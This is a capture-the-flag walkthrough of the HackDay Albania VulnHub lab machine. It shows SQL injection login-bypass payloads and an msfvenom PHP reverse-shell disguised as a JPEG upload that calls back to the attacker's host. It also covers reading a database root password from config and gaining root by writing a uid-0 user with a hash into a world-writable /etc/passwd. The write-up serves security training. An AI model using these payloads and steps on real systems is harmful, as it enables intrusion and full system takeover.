1 -- <a href="#discScan">Discovery and Scanning</a><br/>
2 -- <a href="#dirHop">Directory Hopping</a><br/>
3 -- <a href="#webApp">Web Application</a><br/>
4 -- <a href="#fileUpload">U gibbe shells pls</a><br/>
5 -- <a href="#mySQL">Select Dead_end FROM MYSQL</a><br/>
6 -- <a href="#passwd">What shadow?</a><br/>


# <a name="discScan">Discovery and Scanning</a>


First let's get the IP address of the VM using netdiscover.


```
 root@kali:~/vulnhub/hackaday# netdiscover -r 192.168.56.0/24 -i eth0


Currently scanning: Finished!   |   Screen View: Unique Hosts      


 611 Captured ARP Req/Rep packets, from 2 hosts.   Total size: 36660
 ____________________________________________________________________________
   IP            At MAC Address     Count     Len  MAC Vendor / Hostname
 -----------------------------------------------------------------------------
 192.168.56.1    08:00:27:26:d9:f1     57    3420  Cadmus Computer Systems
 192.168.56.100  08:00:27:98:0d:5f    554   33240  Cadmus Computer Systems


```

Next up is to see what nmap can tell us about this box.

```
root@kali:~/vulnhub/hackaday# nmap -sS -A -p- -T4 -oN nmap.log 192.168.56.100
```


```
root@kali:~/vulnhub/hackaday# cat nmap.log
# Nmap 7.31 scan initiated Sun Nov 20 19:35:44 2016 as: nmap -sS -A -p- -T4 -oN nmap.log 192.168.56.100
Warning: 192.168.56.100 giving up on port because retransmission cap hit (6).
Nmap scan report for 192.168.56.100
Host is up (0.00072s latency).
Not shown: 65533 closed ports
PORT     STATE SERVICE VERSION
22/tcp   open  ssh     OpenSSH 7.2p2 Ubuntu 4ubuntu2.1 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   2048 39:76:a2:f0:82:5f:1f:75:0d:e4:c4:c5:a7:48:b1:58 (RSA)
|_  256 21:fe:63:45:2c:cb:a1:f1:b6:ba:36:dd:ed:d3:d9:48 (ECDSA)
8008/tcp open  http    Apache httpd 2.4.18 ((Ubuntu))
| http-robots.txt: 26 disallowed entries (15 shown)
| /rkfpuzrahngvat/ /slgqvasbiohwbu/ /tmhrwbtcjpixcv/
| /vojtydvelrkzex/ /wpkuzewfmslafy/ /xqlvafxgntmbgz/ /yrmwbgyhouncha/
| /zsnxchzipvodib/ /atoydiajqwpejc/ /bupzejbkrxqfkd/ /cvqafkclsyrgle/
|_/unisxcudkqjydw/ /dwrbgldmtzshmf/ /exschmenuating/ /fytdinfovbujoh/
|_http-server-header: Apache/2.4.18 (Ubuntu)
|_http-title: HackDay Albania 2016
MAC Address: 08:00:27:98:0D:5F (Oracle VirtualBox virtual NIC)
Device type: general purpose
Running: Linux 3.X|4.X
OS CPE: cpe:/o:linux:linux_kernel:3 cpe:/o:linux:linux_kernel:4
OS details: Linux 3.2 - 4.4
Network Distance: 1 hop
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel


TRACEROUTE
HOP RTT     ADDRESS
1   0.72 ms 192.168.56.100


OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
# Nmap done at Sun Nov 20 20:00:59 2016 -- 1 IP address (1 host up) scanned in 1515.25 seconds
```
SSH doesn't give us anything interesting but we've got a website on port 8008. The main website doesn't seem to give us anything useful (although entertaining).

![image000](https://raw.githubusercontent.com/DavidBrosnan/Walkthroughs/master/images/Hackday-Albania/image_000.png)

Translated text:
If I am, I know where to go;)

Nmap was nice enough to point out the crazy entries in the robots.txt file. Now to grab the file and parse out the directories to use it in a bruteforce list.
	

# <a name="dirHop">Directory Hopping</a>
```
root@kali:~/vulnhub/hackaday# wget 192.168.56.100:8008/robots.txt


root@kali:~/vulnhub/hackaday/http-8008# cat robots.txt | cut -d ":" -f 2 | tr -d " " > robots.parsed


root@kali:~/vulnhub/hackaday/http-8008# cat robots.parsed
/rkfpuzrahngvat/
/slgqvasbiohwbu/
/tmhrwbtcjpixcv/
/vojtydvelrkzex/
/wpkuzewfmslafy/
/xqlvafxgntmbgz/
/yrmwbgyhouncha/
/zsnxchzipvodib/
/atoydiajqwpejc/
/bupzejbkrxqfkd/
/cvqafkclsyrgle/
/unisxcudkqjydw/
/dwrbgldmtzshmf/
/exschmenuating/
/fytdinfovbujoh/
/gzuejogpwcvkpi/
/havfkphqxdwlqj/
/ibwglqiryexmrk/
/jcxhmrjszfynsl/
/kdyinsktagzotm/
/lezjotlubhapun/
/mfakpumvcibqvo/
/ngblqvnwdjcrwp/
/ohcmrwoxekdsxq/
/pidnsxpyfletyr/
/qjeotyqzgmfuzs/
```
Run it through wfuzz to see if any of the directories differ from the herd. 

```
root@kali:~/vulnhub/hackaday/http-8008# wfuzz -c -z file,/root/vulnhub/hackaday/http-8008/robots.parsed -
-sc 200 http://192.168.56.100:8008FUZZ                                                                   
********************************************************
* Wfuzz 2.1.3 - The Web Bruteforcer                      *
********************************************************


Target: http://192.168.56.100:8008FUZZ
Total requests: 26


==================================================================
ID      Response   Lines      Word         Chars          Request
==================================================================


00000:  C=200      9 L        14 W          165 Ch        "/atoydiajqwpejc/"
00001:  C=200      9 L        14 W          165 Ch        "/cvqafkclsyrgle/"
00002:  C=200      1 L         7 W           37 Ch        "/unisxcudkqjydw/"
00003:  C=200      9 L        14 W          165 Ch        "/exschmenuating/"
00004:  C=200      9 L        14 W          165 Ch        "/dwrbgldmtzshmf/"
00005:  C=200      9 L        14 W          165 Ch        "/rkfpuzrahngvat/"
00006:  C=200      9 L        14 W          165 Ch        "/vojtydvelrkzex/"
00007:  C=200      9 L        14 W          165 Ch        "/slgqvasbiohwbu/"
00008:  C=200      9 L        14 W          165 Ch        "/tmhrwbtcjpixcv/"
00009:  C=200      9 L        14 W          165 Ch        "/bupzejbkrxqfkd/"
00010:  C=200      9 L        14 W          165 Ch        "/havfkphqxdwlqj/"
00011:  C=200      9 L        14 W          165 Ch        "/gzuejogpwcvkpi/"
00012:  C=200      9 L        14 W          165 Ch        "/mfakpumvcibqvo/"
00013:  C=200      9 L        14 W          165 Ch        "/kdyinsktagzotm/"
00014:  C=200      9 L        14 W          165 Ch        "/jcxhmrjszfynsl/"
00015:  C=200      9 L        14 W          165 Ch        "/ngblqvnwdjcrwp/"
00016:  C=200      9 L        14 W          165 Ch        "/fytdinfovbujoh/"
00017:  C=200      9 L        14 W          165 Ch        "/ibwglqiryexmrk/"
00018:  C=200      9 L        14 W          165 Ch        "/ohcmrwoxekdsxq/"
00019:  C=200      9 L        14 W          165 Ch        "/qjeotyqzgmfuzs/"
00020:  C=200      9 L        14 W          165 Ch        "/lezjotlubhapun/"
00021:  C=200      9 L        14 W          165 Ch        "/wpkuzewfmslafy/"
00022:  C=200      9 L        14 W          165 Ch        "/yrmwbgyhouncha/"
00023:  C=200      9 L        14 W          165 Ch        "/xqlvafxgntmbgz/"
00024:  C=200      9 L        14 W          165 Ch        "/zsnxchzipvodib/"
00025:  C=200      9 L        14 W          165 Ch        "/pidnsxpyfletyr/"


Total time: 0.711820
Processed Requests: 26
Filtered Requests: 0
Requests/sec.: 36.52604


```


Looks like “/unisxcudkqjydw/” is our winner.

![image00](https://raw.githubusercontent.com/DavidBrosnan/Walkthroughs/master/images/Hackday-Albania/image00.png)


Adding /vulnbank/ to the end of the URL gives us a directory listing which leads us to…..

![image01](https://raw.githubusercontent.com/DavidBrosnan/Walkthroughs/master/images/Hackday-Albania/image01.png)


A wonderful login screen! 

# <a name="webApp">Web Application</a>


<p> 
So I’m sure upon seeing this screen everyone’s gut instinct is immediately to try a SQL injection.


Let’s try putting in a single quote.

![image02](https://raw.githubusercontent.com/DavidBrosnan/Walkthroughs/master/images/Hackday-Albania/image02.png)




Looks like SQL injection is the way to go. I tried some variations of ` ‘ OR 1=1 -- ` and other ones off the top of my head. I’d be lying if I didn’t mention I was getting annoyed by this one and tried blasting it with SQLmap and was met with some buggy results.


Finally I tried something I thought had 0 chance of working, ` OR ‘a’=’a’ -- `. Lo and behold:

![image04](https://raw.githubusercontent.com/DavidBrosnan/Walkthroughs/master/images/Hackday-Albania/image04.png)


Looks like we have a file upload to tinker with.

# <a name="fileUpload">U gibbe shells pls</a>


Playing with the ticket we get greeted by:

![image06](https://raw.githubusercontent.com/DavidBrosnan/Walkthroughs/master/images/Hackday-Albania/image06.png)

Let's make a php payload with msfvenom and change the extension to a jpeg.
```
root@kali:~/vulnhub/hackaday/http-8008# msfvenom -p php/meterpreter/reverse_tcp LPORT=4444 LHOST=192.168.56.101 -f raw -o shell.php


root@kali:~/vulnhub/hackaday/http-8008# cp shell.php shell.jpg
```
In case the file load checks for the headers  I added  "JFIF\x00" to the beginning of the payload for good measure.

![image05](https://raw.githubusercontent.com/DavidBrosnan/Walkthroughs/master/images/Hackday-Albania/image05.png)<br/>
![image03](https://raw.githubusercontent.com/DavidBrosnan/Walkthroughs/master/images/Hackday-Albania/image03.png)

Awesome it worked! Now lets fire up Metasploit and start up a handler

```
msf > use exploit/multi/handler
msf exploit(handler) > set LHOST 192.168.56.101
LHOST => 192.168.56.101
msf exploit(handler) > set LPORT 4444
LPORT => 4444
msf exploit(handler) > run


[*] Started reverse TCP handler on 192.168.56.101:4444
[*] Starting the payload handler...
```


Now we click “View Ticket” and boom the php code gets run and we recieve:


```
[*] Sending stage (33721 bytes) to 192.168.56.100
[*] Meterpreter session 4 opened (192.168.56.101:4444 -> 192.168.56.100:40546) at 2016-11-23 15:40:36 -0500


meterpreter > pwd
/var/www/html/unisxcudkqjydw/vulnbank/client
meterpreter > shell
Process 9676 created.
Channel 0 created.
which python
pwd
/var/www/html/unisxcudkqjydw/vulnbank/client
www-data@hackday:/var/www/html/unisxcudkqjydw/vulnbank/client$ ls /usr/bin/ | grep python
<tml/unisxcudkqjydw/vulnbank/client$ ls /usr/bin/ | grep python
dh_python3
python3
python3.5
python3.5m
python3m
python3 -c 'import pty; pty.spawn("/bin/bash")'
www-data@hackday:/var/www/html/unisxcudkqjydw/vulnbank/client$ whoami
whoami
www-data
www-data@hackday:/var/www/html/unisxcudkqjydw/vulnbank/client$
```
I wonder if it was intentional to not have python 2.7 installed to throw people off. I was about to start researching other methods of getting a tty before I luckily decided to take a peek at /usr/bin for python3.


Since that SQL injection had been causing me a fair share of headaches I decided to take a peek at what the login function looked like.


```
function check_login($username,$password){


          


        $username = str_ireplace("OR", "", $username);
        $username = str_ireplace("UNION", "", $username);
        $username = str_ireplace("AND", "", $username);
        $password = str_ireplace("'","",$password);
        $sql_query = "SELECT ID FROM klienti where `username` = '$username' and `password` = '$password';";
        $result = mysqli_fetch_assoc(execute_query($sql_query));
        $result = $result["ID"];                                                                       
        if($result >= 1){                         
                return $result;                                                                          
        }else{
                return -1;                                                                   
                }
                                                                          
                         
}                        
```
My payload: ‘ OR ‘a’=’a’ -- 

The query after applying the input validation:

```
SELECT ID FROM klienit where `username` = ‘ ‘a’=’a’ -- and …
```

I’m not exactly sure why this resolved correctly when ‘ OR 1=1 -- didn’t, but I retried it with:


`‘ oandr 1=1 -- `, this worked and may have been the originally intended solution :).


# <a name="mySQL">Select Dead_end FROM MYSQL</a>


Looking in the config.php file I see there is a database password:


```
config.php-     $db_user = "root";
config.php:     $db_password = "NuCiGoGo321";
```


Logging in I take a look around


```

mysql> use bank_database;
use bank_database;
Reading table information for completion of table and column names
You can turn off this feature to get a quicker startup with -A

Database changed
mysql> show tables;
show tables;
+-------------------------+
| Tables_in_bank_database |
+-------------------------+
| klienti                 |
| tickets                 |
+-------------------------+
2 rows in set (0.00 sec)


mysql> Select * FROM klienti;
Select * FROM klienti;
+----+-------------+---------+---------+----------+------------+
| ID | emer        | mbiemer | bilanci | username | password   |
+----+-------------+---------+---------+----------+------------+
|  1 | Charles D.  | Hobson  |   25000 | hobson   | Charles123 |
|  2 | Jeffery     | Fischer |  120000 | jeff     | jeff321    |
+----+-------------+---------+---------+----------+------------+
2 rows in set (0.00 sec)

```
I tried logging into jeff321 on the web app to see if we’d get any additional features but there seemed to be no difference.


Lets try to see if we can create a file...

```

SELECT "test" INTO OUTFILE "/tmp/file";
ERROR 1290 (HY000): The MySQL server is running with the --secure-file-priv option so it cannot execute this statement


mysql> SELECT "test" INTO DUMPFILE "/tmp/file";
SELECT "test" INTO DUMPFILE "/tmp/file";
ERROR 1290 (HY000): The MySQL server is running with the --secure-file-priv option so it cannot execute this statement

```

That didn’t work let’s see if getting a shell from mysql gives us anything?

```

mysql> \! whoami
\! whoami
www-data
mysql> \! /bin/bash
\! /bin/bash
www-data@hackday:/var/www/html/unisxcudkqjydw/vulnbank/client$ whoami
whoami
www-data

```

I couldn’t manage to find anything useful inside the database so I decided to roll-back and try to enumerate more of the box.


This lead to me to accidentally stumbling upon:

```

www-data@hackday:/var/www/html/unisxcudkqjydw/vulnbank/client$ ls -l /etc/passwd
<tml/unisxcudkqjydw/vulnbank/client$ ls -l /etc/passwd
-rw-r--rw- 1 myroot root 1754 Nov 22 13:42 /etc/passwd

```

Passwd is world writeable! Even though I kind of tripped my way into the answer here is something you could’ve done to identify it. Searching /etc/ for a world writable file:


```

www-data@hackday:/var/www/html/unisxcudkqjydw/vulnbank/client$ find /etc/ -maxdepth 1 -perm /o+w 2>/dev/null
<k/client$ find /etc/ -maxdepth 1 -perm /o+w 2>/dev/null                     
/etc/vtrgb
/etc/passwd
/etc/resolv.conf
/etc/os-release
/etc/mtab
/etc/localtime

```
	
# <a name="passwd">What shadow?</a>

So what can we do with a writable passwd file? Before making any changes I decided to download the file locally and make a copy to do my changes on my machine. I also took a snapshot of the virtual machine just in case (I recommend this step).

```

www-data@hackday:/var/www/html/unisxcudkqjydw/vulnbank/client$ ^Z
Background channel 0? [y/N]  y
meterpreter > download /etc/passwd
[*] downloading: /etc/passwd -> passwd
[*] download   : /etc/passwd -> passwd
meterpreter >

```
First idea was to try giving www-data a uid of 0.
```

www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
To
www-data:x:0:33:www-data:/var/www:/usr/sbin/nologin

```
This resulted in some general shell weirdness.
```

www-data@hackday:/etc$ id
id
uid=33 gid=33(www-data) groups=33(www-data)
www-data@hackday:/etc$ /bin/bash
/bin/bash
I have no name!@hackday:/etc$ whoami
whoami
whoami: cannot find name for user ID 33

```
I tried restarting the machine to see if www-data would work with the changed uid. It was at this point apache decided to fail on startup of the VM. Restoring to my snapshot was the natural next step...

So now I had to look at this problem from a different angle. What if I try adding a new user with uid 0?

```

myroot:x:0:0:root:/root:/bin/bash

```
I was hoping that if there is no entry for this user “myroot” in the shadow file that the password would just be blank?
```

www-data@hackday:/etc$ su myroot
su myroot
Password:


su: Authentication failure

```
No such luck. After doing some reading I randomly pulled from the cobwebs of my brain my college professor talking about the hashes being moved from passwd to the shadow file was something done to increase security of systems. So I wondered if it was an “opt-in” feature where if I put the user’s password hash directly into passwd it’ll still work properly…


I originally just created a user on my local file system and copied his password hash but for anyone looking for a more elegant way of generating the passwd hash:
```
root@kali:/etc# mkpasswd -m SHA-512 test123 QgZYqGIb
$6$QgZYqGIb$DqmcNKMZJvCBn1w7dovZGyZtgnAtMo87.yumgL9MZeJ5ibWR.SUfE/dDBY1nj7dH34JCqXogtVksYd50uXkHx0


myroot:$6$QgZYqGIb$DqmcNKMZJvCBn1w7dovZGyZtgnAtMo87.yumgL9MZeJ5ibWR.SUfE/dDBY1nj7dH34JCqXogtVksYd50uXkHx0:0:0:root:/root:/bin/bash 
```
Now all that’s left is to upload the passwd file with this new entry and login with `test123`...


```
meterpreter > upload passwd                                                  
[*] uploading  : passwd -> passwd                                       
[*] uploaded   : passwd -> passwd        
meterpreter > channel -i 0               
Interacting with channel 0...            
                                                       
su myroot                                     
su myroot                             
Password: test123                                      
                                                 
myroot@hackday:/etc# cd /root                      
cd /root                      
myroot@hackday:~# ls
ls                  
flag.txt
myroot@hackday:~# cat flag.txt
cat flag.txt                  
Urime,      
Tani nis raportin!
                  
d5ed38fdbf28bc4e58be142cf5a17cf5
```

Translating to: Congratulations, Now begins the report!

This was a fun VM and glad it could be the subject of my first writeup.
Thank you R-73en for creating this VM and Vulnhub for hosting it!